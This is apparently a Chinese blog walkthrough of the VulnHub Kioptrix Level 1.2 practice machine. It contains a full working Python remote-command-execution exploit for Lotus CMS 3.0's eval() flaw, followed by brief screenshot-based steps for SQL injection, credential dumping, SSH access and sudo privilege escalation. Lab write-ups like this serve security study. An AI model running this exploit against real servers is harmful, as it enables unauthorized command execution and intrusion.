---
title: "VulnHub · Kioptrix Level 1.2"
published: 2024-10-11T13:48:00.000+00:00
description: "LotusCMS漏洞，利用脚本： sql注入 脱裤，发现账号密码： ssh直接连接报错: 修复，添加一个配置文件即可： 重新连接： sudo -l 报错： 修复一下： export TERM=xterm 然后就是研究这个东西的用法了，按了半"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

## 渗透

LotusCMS漏洞，利用脚本：

```
#!/usr/bin/python
# Lotus CMS 3.0 eval() Remote Command Execition Exploit
# flaw in router() function, original write-up: http://secunia.com/secunia_research/2011-21/
# Auther Vaibhav Joshi(https://twitter.com/vj0shii)
import sys,requests,os

def execute(URL):
    os.system("clear")
    print("\t--------------------------------------------------------------")
    print("\t|        Lotus CMS 3.0 eval() Remote Command Execition       |")
    print("\t--------------------------------------------------------------")
    print("\t| Reference : http://secunia.com/secunia_research/2011-21/   |")
    print("\t| By        : Vaibhav Joshi                                  |")
    print("\t--------------------------------------------------------------")
    while True:
        loginurl = URL+"index.php"
        command = raw_input("# ")
        if command == "exit":
            print("Goodbye!")
            exit(0)
        payload = "index');${system('"+command+"')};#"
        r = requests.post(loginurl,headers={'Content-Type': 'application/x-www-form-urlencoded'},data={'page': payload})
        text = r.text
        t = text.split("</html>")
        print(t[1])


def Verify(URL):
    r = requests.get(URL,allow_redirects=False)
    if r.status_code != 200:
        print("Url is not valid")
        exit(0)

try:
    print("\t--------------------------------------------------------------")
    print("\t|        Lotus CMS 3.0 eval() Remote Command Execition       |")
    print("\t--------------------------------------------------------------")
    print("\t| Reference : http://secunia.com/secunia_research/2011-21/   |")
    print("\t| By        : Vaibhav Joshi                                  |")
    print("\t--------------------------------------------------------------")
    if len(sys.argv) < 3:
        print("\t| Usage     : %s <IP> <PORT>                            |" % sys.argv[0])
        print("\t--------------------------------------------------------------")
        sys.exit()
    host = sys.argv[1]
    port = sys.argv[2]
    loc = raw_input("Enter Home page URI of CMS (Default /): ")
    if loc == "":
        loc = "/"
    URL = "http://" + host + ":" + port + loc
    Verify(URL)
    execute(URL)

except Exception as error:
    print 'Caught this error: ' + repr(error)
```

![](./img-02.webp)

sql注入

![](./img-03.webp)

脱裤，发现账号密码：

![](./img-04.webp)

ssh直接连接报错:

![](./img-05.webp)

修复，添加一个配置文件即可：

![](./img-06.webp)

重新连接：

![](./img-07.webp)

## 提权

sudo -l 

![](./img-08.webp)

报错：

![](./img-09.webp)

修复一下：

export TERM=xterm

![](./img-10.webp)

然后就是研究这个东西的用法了，按了半天的键盘，发现主要是靠F数字键进行使用的：

F3打开文件，编辑文件

![](./img-11.webp)

![](./img-12.webp)